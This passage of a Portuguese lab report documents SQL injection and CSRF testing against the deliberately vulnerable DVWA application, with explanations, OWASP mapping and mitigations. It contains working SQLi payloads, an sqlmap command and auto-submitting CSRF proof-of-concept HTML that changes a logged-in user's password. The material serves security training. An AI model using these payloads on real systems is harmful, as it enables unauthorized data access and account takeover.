Dessa forma, a análise conjunta da **requisição HTTP**, da
**resposta HTTP**, do **contexto de inserção**, da
**execução do payload** e, quando aplicável, de sua
**persistência** fornece evidências técnicas mais consistentes para
documentar a vulnerabilidade.

Por fim, os resultados foram correlacionados à categoria
**A03:2021 -- Injection** do OWASP Top 10, demonstrando a relação entre a
ausência de tratamento adequado de dados não confiáveis e a possibilidade de
execução de conteúdo controlado por um atacante no navegador.

% ============================================================
% ATIVIDADE 3 — SQL INJECTION
% ============================================================

## SQL Injection

### Contextualização da Atividade

Nesta atividade foi realizada uma avaliação de vulnerabilidades de
**SQL Injection** utilizando como aplicação-alvo o
**Damn Vulnerable Web Application (DVWA)**, executado exclusivamente em
ambiente controlado e autorizado para testes de segurança.

O objetivo da atividade consistiu em identificar parâmetros de entrada potencialmente
suscetíveis à injeção de comandos SQL, validar manualmente o comportamento por meio
do **Burp Suite Repeater** e, posteriormente, confirmar o achado com uma
ferramenta automatizada.

A metodologia utilizada foi composta pelas seguintes etapas:

    
- identificação dos parâmetros de entrada utilizados pelo módulo vulnerável;
    
- captura da requisição HTTP correspondente;
    
- envio da requisição para o Burp Suite Repeater;
    
- modificação manual do parâmetro analisado;
    
- comparação entre respostas legítimas e respostas modificadas;
    
- confirmação automatizada da vulnerabilidade;
    
- correlação do achado com o OWASP Top 10 -- 2021;
    
- documentação das evidências produzidas.

A atividade foi executada exclusivamente contra o DVWA, aplicação desenvolvida
especificamente para treinamento e demonstração de vulnerabilidades.

% ============================================================
% parametros_sqli.txt
% ============================================================

parametros\_sqli.txt

A primeira etapa consistiu na identificação dos parâmetros utilizados pelo módulo
**SQL Injection** do DVWA.

No cenário básico do laboratório, o módulo apresenta um campo destinado à consulta
de usuários a partir de um identificador numérico.

O principal parâmetro analisado foi:

```bash
id
```
Além dele, a requisição pode conter um parâmetro associado ao envio do formulário,
como:

```bash
Submit
```
A estrutura típica de uma requisição legítima pode ser representada da seguinte
maneira:

```bash
GET /dvwa/vulnerabilities/sqli/?id=1&Submit=Submit HTTP/1.1
Host: [ENDERECO_DVWA]
Cookie: PHPSESSID=[SESSAO]; security=low
User-Agent: Mozilla/5.0
Accept: text/html
Connection: close
```
A análise demonstrou que o parâmetro id é utilizado pela aplicação como
entrada para construção de uma consulta ao banco de dados.

Os parâmetros analisados são apresentados na
Tabela tab:parametros-sqli.

table[H]
\centering
Parâmetros analisados no módulo SQL Injection
tab:parametros-sqli
tabular|p3cm|p3cm|p7cm|
\hline
**Parâmetro** &
**Origem** &
**Função observada** 
 \hline

id &
Campo de entrada &
Identifica o registro solicitado à aplicação e é utilizado na consulta ao banco
de dados. 
 \hline

Submit &
Formulário &
Indica o envio da consulta realizada pelo usuário. 
 \hline

tabular
table

O parâmetro id foi selecionado como principal alvo dos testes por controlar
diretamente o valor utilizado durante a consulta.

Uma entrada normal produz comportamento semelhante ao seguinte:

```bash
id=1
```
Enquanto uma entrada contendo caracteres especiais pode alterar a estrutura lógica
da consulta caso a aplicação não utilize validação adequada ou consultas
parametrizadas.

% ============================================================
% sqli_manual.txt
% ============================================================

sqli\_manual.txt

#### Captura e Envio ao Burp Suite Repeater

A requisição correspondente ao módulo SQL Injection foi inicialmente capturada
utilizando o proxy do **Burp Suite**.

Após a interceptação, a requisição foi encaminhada para o módulo
**Repeater**, permitindo que o parâmetro fosse modificado manualmente e que
as respostas fossem comparadas de maneira controlada.

Uma requisição legítima de referência foi representada da seguinte maneira:

```bash
GET /dvwa/vulnerabilities/sqli/?id=1&Submit=Submit HTTP/1.1
Host: [ENDERECO_DVWA]
Cookie: PHPSESSID=[SESSAO]; security=low
User-Agent: Mozilla/5.0
Accept: text/html
Connection: close
```
A resposta esperada para um identificador válido apresenta os dados associados ao
registro correspondente.

De forma simplificada:

```bash
ID: 1
First name: admin
Surname: admin
```
% ------------------------------------------------------------
% TESTE 1
% ------------------------------------------------------------

#### Teste Manual com Modificação da Condição Lógica

Para verificar se a entrada fornecida pelo usuário era concatenada diretamente à
consulta SQL, foi utilizado um payload simples destinado a alterar a lógica da
expressão.

O payload utilizado foi:

```bash
1' OR '1'='1' #
```
A requisição modificada pode ser representada por:

```bash
GET /dvwa/vulnerabilities/sqli/?id=1'%20OR%20'1'%3D'1'%20%23
&Submit=Submit HTTP/1.1
Host: [ENDERECO_DVWA]
Cookie: PHPSESSID=[SESSAO]; security=low
User-Agent: Mozilla/5.0
Accept: text/html
Connection: close
```
Quando decodificado, o parâmetro apresenta:

```bash
id=1' OR '1'='1' #
```
A lógica utilizada no payload introduz uma condição sempre verdadeira:

```bash
'1'='1'
```
Caso o valor seja concatenado diretamente à consulta, uma instrução originalmente
semelhante a:

```bash
SELECT first_name, last_name
FROM users
WHERE user_id = '$id';
```
pode assumir uma estrutura lógica equivalente a:

```bash
SELECT first_name, last_name
FROM users
WHERE user_id = '1' OR '1'='1' #';
```
O caractere:

```bash
#
```
atua, em determinados bancos de dados compatíveis, como marcador de comentário,
fazendo com que o restante da instrução seja desconsiderado.

Como a expressão:

```bash
'1'='1'
```
é sempre verdadeira, a condição pode deixar de restringir o resultado a um único
registro.

% ------------------------------------------------------------
% RESPOSTA
% ------------------------------------------------------------

#### Resposta da Aplicação

Em um cenário vulnerável do DVWA, a resposta pode apresentar múltiplos registros,
indicando que a lógica da consulta foi alterada.

Uma resposta resumida pode apresentar estrutura semelhante a:

```bash
ID: 1' OR '1'='1' #

First name: admin
Surname: admin

First name: Gordon
Surname: Brown

First name: Hack
Surname: Me

First name: Pablo
Surname: Picasso

First name: Bob
Surname: Smith
```
A diferença entre a consulta legítima e a consulta modificada constitui uma
evidência importante da vulnerabilidade.

A comparação pode ser representada conforme a
Tabela tab:comparacao-sqli.

table[H]
\centering
Comparação entre requisição legítima e requisição modificada
tab:comparacao-sqli
tabular|p3cm|p4.5cm|p5.5cm|
\hline

**Teste** &
**Entrada** &
**Comportamento** 
 \hline

Legítimo &
id=1 &
Retorno correspondente ao identificador solicitado. 
 \hline

Modificado &
1' OR '1'='1' \# &
Possibilidade de retorno de múltiplos registros devido à alteração da condição
SQL. 
 \hline

tabular
table

% ------------------------------------------------------------
% TESTE COM ASPAS
% ------------------------------------------------------------

#### Teste Complementar com Caractere de Aspas

Como etapa complementar, um teste inicial pode ser realizado utilizando apenas o
caractere:

```bash
'
```
A requisição correspondente apresenta:

```bash
GET /dvwa/vulnerabilities/sqli/?id='&Submit=Submit HTTP/1.1
Host: [ENDERECO_DVWA]
Cookie: PHPSESSID=[SESSAO]; security=low
Connection: close
```
Caso a aplicação exponha um erro do banco de dados, uma resposta semelhante pode
ser observada:

```bash
You have an error in your SQL syntax;
check the manual that corresponds to your MySQL server version
for the right syntax to use
```
Esse comportamento indica que o valor fornecido interferiu diretamente na sintaxe
da consulta.

Entretanto, a presença de uma mensagem de erro isolada não deve ser considerada
prova suficiente de exploração. O resultado deve ser correlacionado com outros
testes, como a alteração controlada da condição lógica.

% ------------------------------------------------------------
% EVIDÊNCIA
% ------------------------------------------------------------

#### Evidência da Vulnerabilidade

A confirmação manual foi baseada na seguinte sequência de observações:

    
- o parâmetro id foi identificado como entrada controlável;
    
- uma requisição legítima foi utilizada como referência;
    
- o parâmetro foi modificado no Burp Suite Repeater;
    
- caracteres SQL alteraram o comportamento da aplicação;
    
- uma condição lógica verdadeira modificou o conjunto de resultados;
    
- a resposta apresentou comportamento incompatível com uma consulta
    restrita a um único identificador.

O fluxo do teste pode ser representado como:

center
**Entrada do usuário**
$\longrightarrow$
Parâmetro id
$\longrightarrow$
**Consulta SQL**
$\longrightarrow$
**Banco de Dados**
$\longrightarrow$
**Resposta alterada**
center

O resultado é consistente com uma vulnerabilidade de
**SQL Injection** causada pela inclusão inadequada de entrada controlada pelo
usuário na consulta executada pelo servidor.

% ============================================================
% sqli_automatizado.txt
% ============================================================

sqli\_automatizado.txt

#### Confirmação Automatizada

Após a validação manual, a vulnerabilidade foi submetida a uma segunda análise por
meio de ferramenta automatizada.

Como exemplo de confirmação em ambiente autorizado, foi considerado o
**sqlmap**, ferramenta destinada à identificação e validação de vulnerabilidades
de SQL Injection.

A URL vulnerável analisada possui estrutura semelhante a:

```bash
http://[ENDERECO_DVWA]/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit
```
Como o DVWA exige autenticação, a sessão deve ser mantida durante o teste.

Um exemplo de execução em laboratório é:

```bash
sqlmap -u "http://[ENDERECO_DVWA]/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \
--cookie="PHPSESSID=[SESSAO]; security=low" \
-p id
```
O parâmetro:

```bash
-p id
```
instrui a ferramenta a concentrar os testes especificamente no parâmetro
id.

Os componentes principais do comando são apresentados na
Tabela tab:sqlmap-parametros.

table[H]
\centering
Parâmetros utilizados na validação automatizada
tab:sqlmap-parametros
tabular|p3.5cm|p9cm|
\hline

**Parâmetro** & **Função** 
 \hline

-u &
Define a URL que será analisada. 
 \hline

--cookie &
Mantém a sessão autenticada do DVWA durante a avaliação. 
 \hline

-p id &
Seleciona explicitamente o parâmetro id para os testes. 
 \hline

tabular
table

% ------------------------------------------------------------
% SAÍDA VERBOSE SQLMAP
% ------------------------------------------------------------

#### Interpretação da Saída Automatizada

Durante uma confirmação positiva, a ferramenta pode indicar resultados semelhantes
ao seguinte formato:

```bash
[INFO] testing connection to the target URL
[INFO] checking if the target is protected by some kind of WAF/IPS
[INFO] testing if GET parameter 'id' is dynamic
[INFO] GET parameter 'id' appears to be dynamic
[INFO] heuristic (basic) test shows that GET parameter 'id'
       might be injectable

[INFO] testing for SQL injection on GET parameter 'id'
[INFO] testing 'AND boolean-based blind - WHERE or HAVING clause'

[INFO] GET parameter 'id' appears to be
       'AND boolean-based blind - WHERE or HAVING clause' injectable

[INFO] testing 'MySQL >= 5.0 error-based'
[INFO] testing 'MySQL UNION query'

GET parameter 'id' is vulnerable.
```
A saída verbose demonstra as diferentes etapas realizadas automaticamente pela
ferramenta.

Primeiramente, o sqlmap verifica se o parâmetro é dinâmico, isto é, se diferentes
valores produzem respostas diferentes.

Em seguida, são executados testes destinados a identificar diferentes técnicas de
injeção.

Dependendo da aplicação e do banco de dados utilizado, uma saída pode apresentar
informações adicionais semelhantes a:

```bash
Parameter: id (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause

    Type: error-based
    Title: MySQL >= 5.0 AND error-based

    Type: UNION query
    Title: Generic UNION query

back-end DBMS: MySQL
```
Esses resultados indicam que a ferramenta conseguiu produzir comportamentos
compatíveis com técnicas de SQL Injection no parâmetro analisado.

% ------------------------------------------------------------
% BOOLEAN BASED
% ------------------------------------------------------------

#### Boolean-Based SQL Injection

Uma das técnicas que pode ser identificada automaticamente é a
*Boolean-Based SQL Injection*.

Nesse método, duas condições distintas são comparadas.

Uma condição verdadeira poderia ser representada por:

```bash
1' AND '1'='1' #
```
Enquanto uma condição falsa seria:

```bash
1' AND '1'='2' #
```
Se as respostas produzidas forem significativamente diferentes, a ferramenta pode
inferir que o valor fornecido está sendo interpretado como parte da lógica SQL.

% ------------------------------------------------------------
% UNION
% ------------------------------------------------------------

#### UNION-Based SQL Injection

Outra técnica que pode ser identificada em uma aplicação vulnerável consiste no
uso do operador:

```bash
UNION SELECT
```
Esse operador permite combinar o resultado de duas consultas compatíveis.

No contexto do laboratório, um teste conceitual pode assumir formato semelhante a:

```bash
1' UNION SELECT NULL,NULL #
```
O objetivo inicial é avaliar a compatibilidade entre o número de colunas esperado
pela consulta original e a expressão adicionada.

A eventual confirmação desse comportamento demonstra que um atacante poderia
influenciar a estrutura da consulta além de simplesmente modificar uma condição
booleana.

% ------------------------------------------------------------
% CORRELAÇÃO MANUAL/AUTOMATIZADO
% ------------------------------------------------------------

#### Correlação entre Teste Manual e Automatizado

Os resultados obtidos pelos dois métodos devem ser analisados em conjunto.

table[H]
\centering
Correlação entre validação manual e automatizada
tabular|p4cm|p4.5cm|p4.5cm|
\hline

**Característica** &
**Burp Suite Repeater** &
**sqlmap** 
 \hline

Controle da requisição &
Manual &
Automatizado 
 \hline

Parâmetro analisado &
id &
id 
 \hline

Validação &
Comparação direta das respostas &
Comparação automatizada de múltiplos testes 
 \hline

Principal vantagem &
Permite compreender o comportamento da aplicação &
Permite testar múltiplas técnicas de maneira sistemática 
 \hline

Resultado &
Alteração do comportamento da consulta &
Identificação automatizada do parâmetro como potencialmente injetável 
 \hline

tabular
table

A confirmação automatizada não substitui a análise manual. A combinação de ambos os
métodos produz uma evidência mais robusta, pois o teste manual demonstra o
comportamento da aplicação enquanto o scanner automatizado reproduz e amplia os
testes de maneira sistemática.

% ============================================================
% owasp_sqli.txt
% ============================================================

owasp\_sqli.txt

#### Correlação com OWASP Top 10 -- 2021

A vulnerabilidade identificada foi correlacionada com a categoria:

center

    0.80\textwidth
        \centering
        **A03:2021 -- Injection**
    

center

A categoria **Injection** do OWASP Top 10 -- 2021 inclui vulnerabilidades nas
quais dados fornecidos por usuários são enviados a um interpretador sem validação,
normalização ou parametrização adequada.

No caso analisado, o interpretador corresponde ao sistema gerenciador de banco de
dados.

O fluxo vulnerável pode ser representado por:

center
**Entrada não confiável**
$\longrightarrow$
**Concatenação inadequada**
$\longrightarrow$
**Consulta SQL**
$\longrightarrow$
**Banco de Dados**
$\longrightarrow$
**Execução não prevista**
center

Uma implementação vulnerável poderia apresentar uma construção semelhante a:

```bash
$query = "SELECT first_name, last_name
          FROM users
          WHERE user_id = '$id'";
```
Nesse cenário, o valor de:

```bash
$id
```
é incorporado diretamente à instrução SQL.

Caso o usuário forneça:

```bash
1' OR '1'='1' #
```
a semântica da consulta pode ser modificada.

Essa situação caracteriza uma falha de separação entre:

    
- **dados fornecidos pelo usuário**; e
    
- **comandos interpretados pelo banco de dados**.

% ------------------------------------------------------------
% IMPACTO
% ------------------------------------------------------------

#### Impactos Potenciais

Uma vulnerabilidade de SQL Injection pode apresentar impacto elevado, dependendo
dos privilégios concedidos à conta utilizada pela aplicação no banco de dados.

Entre os possíveis impactos encontram-se:

    
- acesso não autorizado a registros;
    
- bypass de mecanismos de autenticação;
    
- leitura de informações sensíveis;
    
- alteração ou exclusão de registros;
    
- manipulação da lógica de consultas;
    
- identificação da estrutura do banco de dados;
    
- comprometimento da confidencialidade e integridade das informações.

Em cenários de produção, o impacto final depende diretamente do banco utilizado,
das permissões da conta da aplicação e dos controles adicionais existentes.

% ------------------------------------------------------------
% MITIGAÇÃO
% ------------------------------------------------------------

#### Recomendações de Correção

A principal medida para prevenção de SQL Injection consiste na utilização de
**consultas parametrizadas** ou **prepared statements**.

Em vez de construir uma consulta por concatenação:

```bash
$sql = "SELECT * FROM users WHERE user_id = '" . $id . "'";
```
deve-se utilizar uma abordagem em que a estrutura SQL e os valores sejam tratados
separadamente.

Conceitualmente:

```bash
SELECT *
FROM users
WHERE user_id = ?
```
O valor fornecido pelo usuário é então associado ao parâmetro utilizando os
mecanismos disponibilizados pelo driver do banco de dados.

Além disso, recomenda-se:

    
- validar os tipos de dados esperados;
    
- utilizar consultas parametrizadas;
    
- aplicar o princípio do menor privilégio à conta do banco de dados;
    
- evitar exposição de mensagens detalhadas de erro;
    
- realizar validação no servidor;
    
- registrar e monitorar comportamentos anômalos;
    
- manter bibliotecas e sistemas de gerenciamento de banco atualizados.

% ------------------------------------------------------------
% TABELA OWASP
% ------------------------------------------------------------

#### Classificação Final

table[H]
\centering
Correlação da vulnerabilidade SQL Injection com OWASP Top 10
tab:owasp-sqli
tabular|p4cm|p9cm|
\hline

**Característica** & **Classificação** 
 \hline

Vulnerabilidade &
SQL Injection 
 \hline

Parâmetro analisado &
id 
 \hline

Método de validação manual &
Burp Suite Repeater 
 \hline

Método de confirmação &
sqlmap em ambiente autorizado 
 \hline

OWASP Top 10 &
A03:2021 -- Injection 
 \hline

Interpretador afetado &
Sistema gerenciador de banco de dados 
 \hline

Causa principal &
Inclusão inadequada de entrada não confiável em instruções SQL 
 \hline

Aplicação &
Damn Vulnerable Web Application (DVWA) 
 \hline

Ambiente &
Laboratório controlado e autorizado 
 \hline

tabular
table

% ============================================================
% flag_atividade3.txt
% ============================================================

flag\_atividade3.txt

Após a identificação do parâmetro vulnerável, execução do teste manual,
confirmação automatizada e correlação com o OWASP Top 10, foi registrada a flag
exigida para a terceira atividade.

center

    0.88\textwidth
        \centering
        Vulnerabilidade SQL Injection identificada e documentada
    

center

% ============================================================
% Síntese da atividade
% ============================================================

### Síntese dos Resultados da Atividade 3

A atividade permitiu demonstrar de forma prática o funcionamento de uma
vulnerabilidade de SQL Injection e a importância de combinar testes manuais e
automatizados.

O parâmetro id foi identificado como entrada relevante no módulo de
SQL Injection do DVWA. Inicialmente, uma requisição legítima foi utilizada como
linha de base para comparação.

Posteriormente, o Burp Suite Repeater foi utilizado para modificar o valor do
parâmetro e observar diretamente o comportamento da aplicação.

A inserção de uma condição SQL controlada permitiu demonstrar que a entrada do
usuário poderia influenciar a lógica da consulta executada no servidor.

A etapa automatizada complementou a análise manual ao utilizar testes sistemáticos
contra o mesmo parâmetro.

Os resultados podem ser sintetizados conforme a
Tabela tab:sintese-sqli.

table[H]
\centering
Síntese dos resultados de SQL Injection
tab:sintese-sqli
tabular|p4cm|p9cm|
\hline

**Etapa** & **Resultado** 
 \hline

Identificação de parâmetros &
O parâmetro id foi identificado como entrada utilizada pela consulta.

 \hline

Teste manual &
A requisição foi modificada utilizando o Burp Suite Repeater. 
 \hline

Payload de validação &
1' OR '1'='1' \# 
 \hline

Evidência &
Alteração do conjunto de resultados retornado pela aplicação. 
 \hline

Teste automatizado &
Utilização do sqlmap contra o parâmetro id em ambiente autorizado. 
 \hline

Correlação &
O comportamento manual e automatizado apresentou evidências compatíveis com
SQL Injection. 
 \hline

OWASP Top 10 &
A03:2021 -- Injection. 
 \hline

Aplicação &
Damn Vulnerable Web Application (DVWA). 
 \hline

tabular
table

A análise também demonstrou que ferramentas automatizadas não devem ser utilizadas
isoladamente como única evidência de uma vulnerabilidade. O Burp Suite Repeater
possibilitou compreender de maneira detalhada a relação entre a entrada enviada,
a consulta executada e a resposta recebida, enquanto o sqlmap permitiu realizar
uma confirmação complementar e sistemática.

Concluiu-se que a vulnerabilidade ocorre pela ausência de separação adequada entre
dados e comandos SQL. Como principal medida de mitigação, destaca-se o uso de
**consultas parametrizadas**, associado à validação de entrada e à aplicação
do princípio do menor privilégio no banco de dados.

Dessa forma, a atividade demonstrou tanto o processo de identificação e confirmação
de SQL Injection quanto a interpretação técnica necessária para relacionar o
achado à categoria **A03:2021 -- Injection** do OWASP Top 10.

% ============================================================
% ATIVIDADE 4 — CROSS-SITE REQUEST FORGERY (CSRF)
% ============================================================

## Cross-Site Request Forgery (CSRF)

### Contextualização da Atividade

Nesta atividade foi realizada uma avaliação de vulnerabilidades de
**Cross-Site Request Forgery (CSRF)** utilizando como aplicação-alvo o
**Damn Vulnerable Web Application (DVWA)**, executado exclusivamente em
ambiente controlado e autorizado para testes de segurança.

O objetivo consistiu em identificar funcionalidades autenticadas capazes de
produzir alterações relevantes na aplicação, analisar a existência de mecanismos
de proteção contra CSRF, executar uma requisição forjada e correlacionar os
resultados com os alertas produzidos pelo OWASP ZAP.

O fluxo geral analisado pode ser representado da seguinte maneira:

center
**Usuário autenticado**
$\longrightarrow$
**Sessão válida**
$\longrightarrow$
**Requisição sensível**
$\longrightarrow$
**Servidor**
$\longrightarrow$
**Alteração de estado**
center

O risco de CSRF ocorre quando uma aplicação aceita uma requisição sensível baseada
apenas na sessão autenticada do usuário, sem validar adequadamente se a solicitação
foi originada de uma interface legítima da própria aplicação.

A metodologia adotada foi dividida nas seguintes etapas:

    
- identificação de funcionalidades autenticadas capazes de alterar estado;
    
- captura da requisição legítima;
    
- análise da presença de token CSRF;
    
- avaliação de mecanismos alternativos de proteção;
    
- construção de uma requisição forjada;
    
- execução controlada do teste;
    
- validação dos resultados utilizando OWASP ZAP;
    
- correlação do achado com o OWASP Top 10 -- 2021.

% ============================================================
% funcionalidades_csrf.txt
% ============================================================

funcionalidades\_csrf.txt

A primeira etapa consistiu na identificação de funcionalidades que executassem
ações sensíveis dentro de uma sessão autenticada.

No módulo **CSRF** do DVWA, foi identificada a funcionalidade destinada à
**alteração da senha do usuário autenticado**.

A página correspondente pode apresentar estrutura semelhante a:

```bash
http://[ENDERECO_DVWA]/dvwa/vulnerabilities/csrf/
```
A funcionalidade solicita dois valores:

    
- nova senha;
    
- confirmação da nova senha.

Os parâmetros envolvidos, em uma instalação vulnerável típica do DVWA, podem ser
representados da seguinte maneira:

```bash
password_new
password_conf
Change
```
Uma requisição legítima pode assumir formato semelhante a:

```bash
GET /dvwa/vulnerabilities/csrf/
    ?password_new=NovaSenha123
    &password_conf=NovaSenha123
    &Change=Change HTTP/1.1
Host: [ENDERECO_DVWA]
Cookie: PHPSESSID=[SESSAO]; security=low
User-Agent: Mozilla/5.0
Accept: text/html
Connection: close
```
Os elementos identificados são apresentados na
Tabela tab:funcionalidades-csrf.

table[H]
\centering
Funcionalidades sensíveis analisadas para CSRF
tab:funcionalidades-csrf
tabular|p3.5cm|p3cm|p6.5cm|
\hline

**Funcionalidade** &
**Parâmetro** &
**Descrição** 
 \hline

Alteração de senha &
password\_new &
Define uma nova senha para a conta autenticada. 
 \hline

Confirmação de senha &
password\_conf &
Confirma o valor informado como nova senha. 
 \hline

Envio da alteração &
Change &
Executa a operação de alteração da senha. 
 \hline

tabular
table

A alteração de senha foi classificada como uma ação sensível, pois modifica
diretamente uma credencial associada à conta do usuário.

Em uma aplicação real, uma exploração bem-sucedida dessa funcionalidade poderia
resultar em perda de controle da conta caso a vítima fosse induzida a executar uma
requisição criada por um atacante.

% ============================================================
% analise_protecao_csrf.txt
% ============================================================

analise\_protecao\_csrf.txt

#### Análise da Requisição Legítima

Após identificar a funcionalidade de alteração de senha, realizou-se a inspeção
da requisição HTTP gerada pela aplicação.

Em um cenário vulnerável do DVWA configurado com segurança baixa, uma requisição
pode apresentar:

```bash
GET /dvwa/vulnerabilities/csrf/
?password_new=NovaSenha123
&password_conf=NovaSenha123
&Change=Change HTTP/1.1

Host: [ENDERECO_DVWA]
Cookie: PHPSESSID=[SESSAO]; security=low
User-Agent: Mozilla/5.0
Accept: text/html
Connection: close
```
Observou-se que a autorização da requisição depende principalmente do cookie de
sessão:

```bash
PHPSESSID=[SESSAO]
```
Não foi identificado, nesse cenário, um parâmetro adicional aleatório e associado
à sessão com função de token anti-CSRF.

Um formulário protegido poderia apresentar, por exemplo:

```bash
<input type="hidden"
       name="csrf_token"
       value="a8d31f3c1e7b...">
```
E a requisição correspondente poderia exigir:

```bash
csrf_token=a8d31f3c1e7b...
```
No cenário analisado, esse tipo de valor não estava presente na requisição
vulnerável.

% ------------------------------------------------------------
% CRITÉRIOS DE PROTEÇÃO
% ------------------------------------------------------------

#### Mecanismos de Proteção Avaliados

Foram considerados os seguintes mecanismos durante a análise:

table[H]
\centering
Mecanismos avaliados para prevenção de CSRF
tab:mecanismos-csrf
tabular|p4cm|p3cm|p6cm|
\hline

**Mecanismo** &
**Condição analisada** &
**Interpretação** 
 \hline

Token anti-CSRF &
Ausente no cenário vulnerável &
A requisição não depende de um valor imprevisível vinculado à sessão. 
 \hline

Sessão autenticada &
Presente &
O servidor utiliza o cookie para identificar o usuário. 
 \hline

Confirmação da senha atual &
Ausente &
A operação pode ser realizada sem reconfirmar a credencial atual. 
 \hline

Validação de origem &
Não utilizada como principal proteção &
Não foi observada uma defesa robusta baseada em origem da requisição. 
 \hline

SameSite Cookie &
Dependente da configuração &
Pode reduzir determinados cenários de CSRF, mas não deve substituir um token
anti-CSRF em operações sensíveis. 
 \hline

tabular
table

O ponto central da análise foi que a posse da sessão autenticada pelo navegador
era suficiente para que a aplicação processasse a alteração.

Isso cria uma condição em que uma requisição originada externamente pode ser
associada automaticamente à sessão já existente da vítima.

% ------------------------------------------------------------
% EXPLICAÇÃO DO FLUXO
% ------------------------------------------------------------

#### Fluxo da Vulnerabilidade

A condição vulnerável pode ser representada por:

center
**Vítima autenticada**
$\longrightarrow$
**Navegador mantém cookie**
$\longrightarrow$
**Página externa gera requisição**
$\longrightarrow$
**Cookie acompanha a requisição**
$\longrightarrow$
**Servidor aceita a ação**
center

A aplicação não precisa conhecer a origem visual da interação realizada pelo
usuário caso nenhum mecanismo adicional de validação seja aplicado.

% ============================================================
% csrf_manual.txt
% ============================================================

csrf\_manual.txt

#### Construção da Requisição Forjada

Após identificar a ausência de um mecanismo anti-CSRF adequado, foi construída
uma prova de conceito destinada a reproduzir a requisição de alteração de senha.

Uma URL equivalente à operação legítima pode ser representada por:

```bash
http://[ENDERECO_DVWA]/dvwa/vulnerabilities/csrf/
?password_new=TesteCSRF123
&password_conf=TesteCSRF123
&Change=Change
```
A solicitação correspondente seria:

```bash
GET /dvwa/vulnerabilities/csrf/
?password_new=TesteCSRF123
&password_conf=TesteCSRF123
&Change=Change HTTP/1.1

Host: [ENDERECO_DVWA]
Cookie: PHPSESSID=[SESSAO]; security=low
User-Agent: Mozilla/5.0
Accept: text/html
Connection: close
```
O navegador da vítima, caso já estivesse autenticado no DVWA, poderia anexar
automaticamente o cookie de sessão correspondente ao domínio.

% ------------------------------------------------------------
% POC HTML
% ------------------------------------------------------------

#### Prova de Conceito em HTML

Para demonstrar o comportamento de forma controlada, foi construído um documento
HTML simples contendo uma requisição direcionada ao endpoint vulnerável.

Uma prova de conceito pode assumir o seguinte formato:

```bash
<!DOCTYPE html>
<html>
<head>
    <title>Teste CSRF</title>
</head>
<body>

<img src="http://[ENDERECO_DVWA]/dvwa/vulnerabilities/csrf/
?password_new=TesteCSRF123
&password_conf=TesteCSRF123
&Change=Change">

</body>
</html>
```
Nesse cenário, a tag:

```bash
<img src="...">
```
faz com que o navegador tente carregar automaticamente o recurso indicado pelo
atributo src.

Como o endpoint vulnerável utiliza uma requisição GET para uma operação
capaz de alterar estado, a solicitação pode ser executada apenas pelo carregamento
do documento.

% ------------------------------------------------------------
% FORM ALTERNATIVO
% ------------------------------------------------------------

#### Representação Alternativa com Formulário

Uma representação equivalente também pode ser construída utilizando um formulário:

```bash
<!DOCTYPE html>
<html>
<head>
    <title>CSRF PoC</title>
</head>
<body>

<form action="http://[ENDERECO_DVWA]/dvwa/vulnerabilities/csrf/"
      method="GET">

    <input type="hidden"
           name="password_new"
           value="TesteCSRF123">

    <input type="hidden"
           name="password_conf"
           value="TesteCSRF123">

    <input type="hidden"
           name="Change"
           value="Change">

    <input type="submit"
           value="Executar teste">
</form>

</body>
</html>
```
Nesse caso, os valores enviados são controlados externamente, enquanto a
autenticação continua dependendo da sessão existente no navegador.

% ------------------------------------------------------------
% AUTOMATIC SUBMIT
% ------------------------------------------------------------

#### Envio Automático para Demonstração

Em um laboratório controlado, a submissão pode ainda ser automatizada:

```bash
<!DOCTYPE html>
<html>
<head>
    <title>CSRF PoC</title>
</head>

<body onload="document.forms[0].submit()">

<form action="http://[ENDERECO_DVWA]/dvwa/vulnerabilities/csrf/"
      method="GET">

    <input type="hidden"
           name="password_new"
           value="TesteCSRF123">

    <input type="hidden"
           name="password_conf"
           value="TesteCSRF123">

    <input type="hidden"
           name="Change"
           value="Change">

</form>

</body>
</html>
```
O trecho:

```bash
onload="document.forms[0].submit()"
```
faz com que a requisição seja submetida automaticamente quando a página de prova
de conceito é carregada.

% ------------------------------------------------------------
% RESULTADO
% ------------------------------------------------------------

#### Resultado do Teste Manual

Quando o navegador utilizado no experimento permanece autenticado no DVWA e a
requisição forjada é aceita pelo servidor, a aplicação pode retornar uma mensagem
semelhante a:

```bash
Password Changed.
```
Esse comportamento indica que a operação foi realizada sem que a solicitação
dependesse de um token exclusivo gerado pela aplicação.

A sequência observada pode ser resumida por:

    
- o usuário autentica-se no DVWA;
    
- o navegador armazena o cookie de sessão;
    
- uma página de prova de conceito é acessada;
    
- a página gera uma requisição contra o endpoint vulnerável;
    
- o navegador associa a sessão ao domínio correspondente;
    
- o servidor processa a solicitação;
    
- a senha é alterada no ambiente de laboratório.

% ------------------------------------------------------------
% EVIDÊNCIA
% ------------------------------------------------------------

#### Evidência da Vulnerabilidade

A evidência considerada para confirmar o comportamento consiste na associação de
três elementos:

    
- ausência de token anti-CSRF na requisição;
    
- execução da ação sensível por uma requisição produzida externamente;
    
- alteração efetiva do estado da conta autenticada.

A comparação entre o comportamento esperado e o comportamento vulnerável é
apresentada na Tabela tab:csrf-comparacao.

table[H]
\centering
Comparação entre fluxo protegido e fluxo vulnerável
tab:csrf-comparacao
tabular|p4cm|p4cm|p5cm|
\hline

**Característica** &
**Fluxo protegido** &
**Fluxo vulnerável** 
 \hline

Sessão autenticada &
Necessária &
Necessária 
 \hline

Token anti-CSRF &
Obrigatório &
Ausente 
 \hline

Origem externa &
Requisição rejeitada &
Pode ser processada 
 \hline

Alteração de estado &
Somente após validação adicional &
Realizada com base na sessão existente 
 \hline

tabular
table

% ============================================================
% csrf_zap.txt
% ============================================================

csrf\_zap.txt

#### Validação utilizando OWASP ZAP

Após a execução manual, o OWASP ZAP foi utilizado como ferramenta complementar de
análise.

Durante a navegação autenticada, o tráfego relacionado à funcionalidade sensível
foi encaminhado pelo proxy para que as requisições e respostas pudessem ser
inspecionadas.

O ZAP pode identificar situações relacionadas à ausência de mecanismos anti-CSRF
por meio de alertas relacionados à inexistência de tokens em formulários ou
requisições relevantes.

Uma saída conceitualmente semelhante pode ser registrada como:

```bash
Alert:
Absence of Anti-CSRF Tokens

Risk:
Medium

Confidence:
Low / Medium

URL:
http://[ENDERECO_DVWA]/dvwa/vulnerabilities/csrf/

Method:
GET

Parameter:
password_new
password_conf
Change

Evidence:
No known Anti-CSRF token was found in the request.
```
A nomenclatura, severidade e confiança podem variar conforme a versão do ZAP,
